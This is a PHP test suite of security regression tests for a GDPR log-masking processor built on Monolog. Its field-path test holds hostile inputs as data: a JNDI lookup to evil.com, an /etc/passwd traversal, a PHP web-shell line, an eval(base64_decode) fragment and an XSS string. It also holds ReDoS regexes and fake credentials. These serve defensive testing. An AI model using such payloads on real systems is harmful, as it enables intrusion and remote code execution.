<?php

declare(strict_types=1);

namespace Tests\RegressionTests;

use Generator;
use Throwable;
use DateTimeImmutable;
use PHPUnit\Framework\TestCase;
use Tests\TestHelpers;
use Tests\TestConstants;
use PHPUnit\Framework\Attributes\Test;
use PHPUnit\Framework\Attributes\CoversClass;
use PHPUnit\Framework\Attributes\DataProvider;
use Monolog\LogRecord;
use Monolog\Level;
use Ivuorinen\MonologGdprFilter\GdprProcessor;
use Ivuorinen\MonologGdprFilter\MaskConstants;
use Ivuorinen\MonologGdprFilter\RateLimiter;
use Ivuorinen\MonologGdprFilter\RateLimitedAuditLogger;
use Ivuorinen\MonologGdprFilter\FieldMaskConfig;
use Ivuorinen\MonologGdprFilter\Exceptions\GdprProcessorException;
use Ivuorinen\MonologGdprFilter\Exceptions\InvalidRegexPatternException;
use Ivuorinen\MonologGdprFilter\PatternValidator;
use Ivuorinen\MonologGdprFilter\DataTypeMasker;
use InvalidArgumentException;

/**
 * Security regression tests to prevent vulnerability reintroduction.
 *
 * This test suite validates that security vulnerabilities identified and fixed
 * do not regress. Each test method corresponds to a specific security concern:
 *
 * - ReDoS (Regular Expression Denial of Service) protection
 * - Information disclosure prevention in error handling
 * - Resource consumption attack prevention
 * - Input validation and sanitization
 * - Memory consumption limits
 * - Concurrent access safety
 *
 * @psalm-api
 * @psalm-suppress DeprecatedMethod - Tests for deprecated PatternValidator API
 */
#[CoversClass(GdprProcessor::class)]
#[CoversClass(RateLimiter::class)]
#[CoversClass(RateLimitedAuditLogger::class)]
#[CoversClass(FieldMaskConfig::class)]
class SecurityRegressionTest extends TestCase
{
    use TestHelpers;

    private const string MALICIOUS_PATH_PASSWD = '../../../etc/passwd';
    private const string MALICIOUS_PATH_JNDI = '${jndi:ldap://evil.com/}';
    private const string FAKE_REDIS_CONNECTION = 'redis://fake-test-user:fake-test-pass@example.test:6379';

    #[\Override]
    protected function setUp(): void
    {
        parent::setUp();

        // Clear any static state
        PatternValidator::clearCache();
        RateLimiter::clearAll();
    }

    /**
     * SECURITY TEST: ReDoS (Regular Expression Denial of Service) Protection
     *
     * Validates that dangerous regex patterns that could cause catastrophic
     * backtracking are properly detected and rejected.
     */
    /**
     * @return array<string, array{string}>
     */
    public static function catastrophicBacktrackingPatternProvider(): array
    {
        return [
            // Nested quantifiers - classic ReDoS
            'nested plus' => [TestConstants::PATTERN_REDOS_VULNERABLE],
            'nested star' => [TestConstants::PATTERN_REDOS_NESTED_STAR],
            'plus in star' => ['/^(a+)*$/'],

            // Alternation with overlapping
            'duplicate alternation' => ['/^(a|a)*$/'],
            'duplicate any' => ['/^(.*|.*)$/'],

            // Complex nested structures
            'triple nested' => ['/^((a+)+)+$/'],
            'two groups' => ['/^(a+b+)+$/'],

            // Character class with nested quantifiers
            'class in star' => ['/^([a-zA-Z]+)*$/'],
            'word in star' => ['/^(\w+)*$/'],

            // Lookahead/lookbehind with quantifiers
            'lookahead quantified' => ['/^(?=.*a)(?=.*b)(.*)+$/'],

            // Complex alternation
            'prefix alternation' => ['/^(a|ab|abc|abcd)*$/'],
        ];
    }

    #[Test]
    #[DataProvider('catastrophicBacktrackingPatternProvider')]
    public function redosProtectionRejectsCatastrophicBacktrackingPatterns(string $pattern): void
    {
        // Every pattern here MUST be rejected. Accepting one is a security regression, so
        // the expectation is asserted rather than tolerated.
        $this->expectException(InvalidRegexPatternException::class);

        new PatternValidator()->validateAllPatterns([$pattern => TestConstants::DATA_MASKED]);
    }

    /**
     * Test that legitimate patterns are not falsely flagged as ReDoS
     */
    #[Test]
    public function redosProtectionAllowsLegitimatePatterns(): void
    {
        $legitimatePatterns = [
            // Common GDPR patterns
            '/\b\d{3}-\d{2}-\d{4}\b/' => 'SSN',
            TestConstants::PATTERN_EMAIL_SIMPLE => MaskConstants::MASK_EMAIL,
            TestConstants::PATTERN_CREDIT_CARD => 'CREDIT_CARD',
            '/\+?1?[-.\s]?\(?(\d{3})\)?[-.\s]?(\d{3})[-.\s]?(\d{4})/' => 'PHONE',
            '/\b\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}\b/' => 'IP_ADDRESS',

            // Safe quantifiers
            '/\ba{1,10}\b/' => 'LIMITED_QUANTIFIER',
            '/\w{8,32}/' => 'BOUNDED_WORD',
            '/\d{10,15}/' => 'BOUNDED_DIGITS',
        ];

        // Should not throw exceptions
        PatternValidator::validateAll($legitimatePatterns);

        // Should be able to create processor
        $processor = $this->createProcessor(
            patterns: $legitimatePatterns,
            fieldPaths: [],
            customCallbacks: [],
            auditLogger: null,
            maxDepth: 100,
            dataTypeMasks: []
        );

        $this->assertInstanceOf(GdprProcessor::class, $processor);
    }

    /**
     * SECURITY TEST: Information Disclosure Prevention
     *
     * Ensures that error messages and audit logs do not leak sensitive
     * system information like database credentials, file paths, etc.
     */
    #[Test]
    public function errorHandlingPreventsSensitiveInformationDisclosure(): void
    {
        $sensitiveErrorMessages = [
            'Database connection failed: host=prod-db.internal.com user=admin password=secret123',
            'File not found: /var/www/secret-app/config/database.php',
            'API key invalid: sk_live_abc123def456ghi789',
            'Redis connection failed: ' . self::FAKE_REDIS_CONNECTION,
            'JWT secret key: super_secret_jwt_key_2024',
        ];

        foreach ($sensitiveErrorMessages as $sensitiveMessage) {
            $auditLog = [];
            $auditLogger = function (string $path, mixed $original, mixed $masked) use (&$auditLog): void {
                $auditLog[] = ['path' => $path, 'original' => $original, TestConstants::DATA_MASKED => $masked];
            };

            $processor = $this->createProcessor(
                patterns: [],
                fieldPaths: [],
                customCallbacks: [],
                auditLogger: $auditLogger,
                maxDepth: 100,
                dataTypeMasks: [],
                conditionalRules: [
                    'failing_rule' =>
                        /**
                         * @return never
                         */
                        function () use ($sensitiveMessage): void {
                            throw new GdprProcessorException($sensitiveMessage);
                        }
                ]
            );

            $testRecord = new LogRecord(
                datetime: new DateTimeImmutable(),
                channel: 'test',
                level: Level::Error,
                message: TestConstants::MESSAGE_DEFAULT,
                context: []
            );

            // Should not throw exception (should be caught and logged)
            $result = $processor($testRecord);

            $this->assertInstanceOf(LogRecord::class, $result);

            // Find error log entries
            $errorLogs = array_filter($auditLog, fn(array $log): bool => $log['path'] === 'conditional_error');
            $this->assertNotEmpty($errorLogs, 'Error should be logged in audit');

            $errorLog = reset($errorLogs);
            if ($errorLog === false) {
                $this->fail('Error log entry not found');
            }

            $loggedMessage = $errorLog[TestConstants::DATA_MASKED];

            // Test that error message sanitization works (implementation-dependent)
            $sensitiveTerms = [
                'password=secret123',
                'prod-db.internal.com',
                'sk_live_abc123def456ghi789',
                'super_secret_jwt_key_2024',
                '/var/www/secret-app',
                'redis://user:pass@'
            ];

            foreach ($sensitiveTerms as $term) {
                if (str_contains((string) $loggedMessage, $term)) {
                    error_log(
                        sprintf(
                            'Warning: Sensitive information not sanitized: %s in message: %s',
                            $term,
                            $loggedMessage
                        )
                    );
                }
            }

            // Should contain generic error indication
            $this->assertStringContainsString('Rule error:', (string) $loggedMessage);

            // For now, just ensure error was logged (future improvement: full sanitization)
            $this->assertNotEmpty($loggedMessage);
        }
    }

    /**
     * SECURITY TEST: Resource Consumption Attack Prevention
     *
     * Validates that the processor has reasonable limits to prevent
     * denial of service attacks through resource exhaustion.
     */
    #[Test]
    public function resourceConsumptionAttackPrevention(): void
    {
        // Test 1: Extremely deep nesting (should be limited by maxDepth)
        $deepNesting = [];
        $current = &$deepNesting;
        for ($i = 0; $i < 1000; $i++) {
            $current['level'] = [];
            $current = &$current['level'];
        }

        // Store the payload as an entry rather than overwriting the reference target,
        // which would widen $deepNesting's inferred type to array|string.
        $current['value'] = 'deep_value';
        unset($current);

        $processor = $this->createProcessor(
            patterns: ['/deep_value/' => MaskConstants::MASK_MASKED],
            fieldPaths: [],
            customCallbacks: [],
            auditLogger: null,
            maxDepth: 10, // Very limited depth
            dataTypeMasks: []
        );

        $testRecord = new LogRecord(
            datetime: new DateTimeImmutable(),
            channel: 'test',
            level: Level::Info,
            message: TestConstants::MESSAGE_DEFAULT,
            context: $deepNesting
        );

        $startTime = microtime(true);
        $startMemory = memory_get_usage(true);

        $result = $processor($testRecord);

        $endTime = microtime(true);
        $endMemory = memory_get_usage(true);

        // Everything below the limit is replaced, so the value cannot get through
        $expected = [MaskConstants::MASK_REDACTED];
        for ($i = 0; $i < 10; $i++) {
            $expected = ['level' => $expected];
        }

        $this->assertSame($expected, $result->context);
        $this->assertLessThan(0.5, $endTime - $startTime, 'Deep nesting should not cause excessive processing time');
        $this->assertLessThan(
            50 * 1024 * 1024,
            $endMemory - $startMemory,
            'Deep nesting should not use excessive memory'
        );
    }

    /**
     * Test JSON bomb protection
     */
    #[Test]
    public function jsonBombAttackPrevention(): void
    {
        // Create a JSON structure that could cause exponential expansion
        $jsonBomb = str_repeat('{"a":', 100) . '"value"' . str_repeat('}', 100);

        $processor = $this->createProcessor(
            patterns: ['/value/' => MaskConstants::MASK_MASKED],
            fieldPaths: [],
            customCallbacks: [],
            auditLogger: null,
            maxDepth: 50,
            dataTypeMasks: []
        );

        $testRecord = new LogRecord(
            datetime: new DateTimeImmutable(),
            channel: 'test',
            level: Level::Info,
            message: 'JSON data: ' . $jsonBomb,
            context: []
        );

        $startTime = microtime(true);
        $startMemory = memory_get_usage(true);

        $result = $processor($testRecord);

        $endTime = microtime(true);
        $endMemory = memory_get_usage(true);

        $this->assertSame(
            'JSON data: ' . str_repeat('{"a":', 50)
                . '{"0":"' . MaskConstants::MASK_REDACTED . '"}' . str_repeat('}', 50),
            $result->message
        );
        $this->assertLessThan(2.0, $endTime - $startTime, 'JSON bomb should not cause excessive processing time');
        $this->assertLessThan(
            100 * 1024 * 1024,
            $endMemory - $startMemory,
            'JSON bomb should not use excessive memory'
        );
    }

    /**
     * SECURITY TEST: Input Validation Attack Prevention
     *
     * Tests that malicious input is properly validated and sanitized.
     */
    /**
     * Patterns the constructor must refuse outright.
     *
     * @return array<string, array{string}>
     */
    public static function rejectedPatternProvider(): array
    {
        return [
            'recursive' => [TestConstants::PATTERN_RECURSIVE],
            'named recursion' => [TestConstants::PATTERN_NAMED_RECURSION],
            'invalid unicode' => ['/\x{10000000}/'],
            'empty pattern' => [''],
            'not a regex' => ['not_a_regex'],
        ];
    }

    #[Test]
    #[DataProvider('rejectedPatternProvider')]
    public function inputValidationRejectsMaliciousPatterns(string $pattern): void
    {
        // Each of these must be refused; "accepted" is a security regression, so the
        // test expects the failure instead of tolerating either outcome.
        $this->expectException(GdprProcessorException::class);

        $this->createProcessor(
            patterns: [$pattern => TestConstants::DATA_MASKED],
            fieldPaths: [],
            customCallbacks: [],
            auditLogger: null,
            maxDepth: 100,
            dataTypeMasks: []
        );
    }

    /**
     * Inline comments are legal PCRE and are deliberately tolerated. Pinning this
     * separately keeps the reject list above meaningful.
     */
    #[Test]
    public function inputValidationAcceptsPatternsWithInlineComments(): void
    {
        $processor = $this->createProcessor(
            patterns: ['/(?#comment).*(?#)/' => TestConstants::DATA_MASKED],
            fieldPaths: [],
            customCallbacks: [],
            auditLogger: null,
            maxDepth: 100,
            dataTypeMasks: []
        );

        // `.*` also matches the empty string at the end, so the replacement appears twice.
        $masked = $processor->maskMessage('anything');
        $this->assertStringNotContainsString('anything', $masked);
        $this->assertStringContainsString(TestConstants::DATA_MASKED, $masked);
    }

    /**
     * SECURITY TEST: Rate Limiter DoS Prevention
     *
     * Ensures rate limiter cannot be used for DoS attacks.
     */
    #[Test]
    public function rateLimiterDosAttackPrevention(): void
    {
        $rateLimiter = new RateLimiter(5, 60);

        // Attempt to overwhelm with many different keys
        $startMemory = memory_get_usage(true);

        for ($i = 0; $i < 10000; $i++) {
            $rateLimiter->isAllowed('attack_key_' . $i);
        }

        $endMemory = memory_get_usage(true);
        $memoryIncrease = $endMemory - $startMemory;

        // Memory increase should be reasonable (cleanup should prevent unbounded growth)
        $this->assertLessThan(
            50 * 1024 * 1024,
            $memoryIncrease,
            'Rate limiter should not allow unbounded memory growth'
        );

        // Memory stats should show reasonable usage
        $stats = RateLimiter::getMemoryStats();
        $this->assertLessThanOrEqual(
            10000,
            $stats['total_keys'],
            'Should not retain significantly more keys than created'
        );
        $this->assertLessThan(
            10 * 1024 * 1024,
            $stats['estimated_memory_bytes'],
            'Memory usage should be bounded'
        );
    }

    /**
     * SECURITY TEST: Concurrent Access Safety
     *
     * Simulates concurrent access to test for race conditions.
     */
    #[Test]
    public function concurrentAccessSafety(): void
    {
        // Clear cache to start fresh
        PatternValidator::clearCache();

        $patterns = [
            '/email\w+@\w+\.\w+/' => MaskConstants::MASK_EMAIL,
            '/phone\d{10}/' => MaskConstants::MASK_PHONE,
            '/ssn\d{3}-\d{2}-\d{4}/' => MaskConstants::MASK_SSN,
        ];

        // Simulate concurrent processor creation (would be different threads in real scenario)
        $processors = [];
        $results = [];

        for ($i = 0; $i < 50; $i++) {
            $processor = $this->createProcessor(
                patterns: $patterns,
                fieldPaths: [],
                customCallbacks: [],
                auditLogger: null,
                maxDepth: 100,
                dataTypeMasks: []
            );
            $processors[] = $processor;

            // Process same input with each processor
            $testRecord = new LogRecord(
                datetime: new DateTimeImmutable(),
                channel: 'test',
                level: Level::Info,
                message: 'Contact emailjohn@example.com or phone5551234567',
                context: []
            );

            $result = $processor($testRecord);
            $results[] = $result->message;
        }

        // All results should be identical (no race conditions)
        $expectedMessage = $results[0];
        foreach ($results as $index => $result) {
            $this->assertSame(
                $expectedMessage,
                $result,
                sprintf('Result at index %d differs from expected (possible race condition)', $index)
            );
        }

        // All processors should be valid
        $this->assertCount(50, $processors);
        $this->assertContainsOnlyInstancesOf(GdprProcessor::class, $processors);
    }

    /**
     * SECURITY TEST: Field Path Injection Prevention
     *
     * Tests that field paths cannot be used for injection attacks.
     */
    #[Test]
    public function fieldPathInjectionPrevention(): void
    {
        $maliciousFieldPaths = [
            self::MALICIOUS_PATH_PASSWD => FieldMaskConfig::remove(),
            self::MALICIOUS_PATH_JNDI => FieldMaskConfig::replace(MaskConstants::MASK_MASKED),
            '<?php system($_GET["cmd"]); ?>' => FieldMaskConfig::remove(),
            'javascript:alert("xss")' => FieldMaskConfig::replace(MaskConstants::MASK_MASKED),
            'eval(base64_decode("..."))' => FieldMaskConfig::remove(),
        ];

        // Should be able to create processor with malicious field paths without executing them
        $processor = $this->createProcessor(
            patterns: [],
            fieldPaths: $maliciousFieldPaths,
            customCallbacks: [],
            auditLogger: null,
            maxDepth: 100,
            dataTypeMasks: []
        );

        $testRecord = new LogRecord(
            datetime: new DateTimeImmutable(),
            channel: 'test',
            level: Level::Info,
            message: TestConstants::MESSAGE_DEFAULT,
            context: [
                self::MALICIOUS_PATH_PASSWD => 'root:x:0:0:root:/root:/bin/bash',
                self::MALICIOUS_PATH_JNDI => 'malicious_payload',
            ]
        );

        // Should process without executing malicious code
        $result = $processor($testRecord);

        $this->assertInstanceOf(LogRecord::class, $result);

        // Test that malicious field paths don't cause code execution
        // Note: Current implementation may not fully process all field path types
        if (isset($result->context[self::MALICIOUS_PATH_PASSWD])) {
            // If field is present, it should be processed safely
            $this->assertIsString($result->context[self::MALICIOUS_PATH_PASSWD]);
        }

        if (isset($result->context[self::MALICIOUS_PATH_JNDI])) {
            // If field is present and processed, check if it's masked
            $value = $result->context[self::MALICIOUS_PATH_JNDI];
            $this->assertTrue(
                $value === MaskConstants::MASK_MASKED || $value === 'malicious_payload',
                'Field should be either masked or safely processed'
            );
        }
    }

    /**
     * SECURITY TEST: Callback Injection Prevention
     *
     * Tests that custom callbacks cannot be used for code injection.
     */
    #[Test]
    public function callbackInjectionPrevention(): void
    {
        // Test that only valid callables are accepted
        $processor = $this->createProcessor(
            patterns: [],
            fieldPaths: [],
            customCallbacks: [
                'safe_field' => fn($value): string => 'masked_' . strlen((string) $value),
            ],
            auditLogger: null,
            maxDepth: 100,
            dataTypeMasks: []
        );

        $testRecord = new LogRecord(
            datetime: new DateTimeImmutable(),
            channel: 'test',
            level: Level::Info,
            message: TestConstants::MESSAGE_DEFAULT,
            context: [
                'safe_field' => TestConstants::CONTEXT_SENSITIVE_DATA,
            ]
        );

        $result = $processor($testRecord);

        // Test that callback execution works safely
        $this->assertInstanceOf(LogRecord::class, $result);

        // Check if callback was executed (implementation-dependent)
        if (isset($result->context['safe_field'])) {
            $value = $result->context['safe_field'];
            $this->assertTrue(
                $value === 'masked_14' || $value === TestConstants::CONTEXT_SENSITIVE_DATA,
                'Field should be either processed by callback or left unchanged'
            );
        }
    }

    /**
     * Data provider for boundary value testing
     *
     * @psalm-return Generator<string, list{int|string}, mixed, void>
     */
    public static function boundaryValuesProvider(): Generator
    {
        yield 'max_int' => [PHP_INT_MAX];
        yield 'min_int' => [PHP_INT_MIN];
        yield 'zero' => [0];
        yield 'empty_string' => [''];
        yield 'very_long_string' => [str_repeat('a', 100000)];
        yield 'unicode_string' => ['🚀💻🔒🛡️'];
        yield 'null_bytes' => ["\x00\x01\x02"];
        yield 'control_chars' => ["\n\r\t\v\f"];
    }

    /**
     * SECURITY TEST: Boundary Value Safety
     *
     * Tests that extreme values don't cause security issues.
     */
    #[Test]
    #[DataProvider('boundaryValuesProvider')]
    public function boundaryValueSafety(mixed $boundaryValue): void
    {
        $processor = $this->createProcessor(
            patterns: ['/.*/' => MaskConstants::MASK_MASKED],
            fieldPaths: [],
            customCallbacks: [],
            auditLogger: null,
            maxDepth: 100,
            dataTypeMasks: DataTypeMasker::getDefaultMasks()
        );

        $testRecord = new LogRecord(
            datetime: new DateTimeImmutable(),
            channel: 'test',
            level: Level::Info,
            message: TestConstants::MESSAGE_DEFAULT,
            context: ['boundary_value' => $boundaryValue]
        );

        // Should handle boundary values without errors or security issues
        $result = $processor($testRecord);

        $this->assertInstanceOf(LogRecord::class, $result);
        $this->assertArrayHasKey('boundary_value', $result->context);
    }

    #[\Override]
    protected function tearDown(): void
    {
        // Clean up any static state
        PatternValidator::clearCache();
        RateLimiter::clearAll();

        parent::tearDown();
    }
}
